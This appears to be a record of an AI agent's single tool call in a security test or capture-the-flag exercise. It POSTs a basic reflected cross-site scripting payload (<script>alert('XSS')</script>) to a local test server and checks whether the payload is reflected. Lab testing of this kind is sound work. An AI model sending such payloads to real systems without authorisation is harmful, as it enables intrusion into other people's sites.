# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check response for reflected payload","directly_call_identifier":"xss_post_solution_basic","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"solution=\u003cscript\u003ealert('XSS')\u003c/script\u003e","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32854/page"}}
```

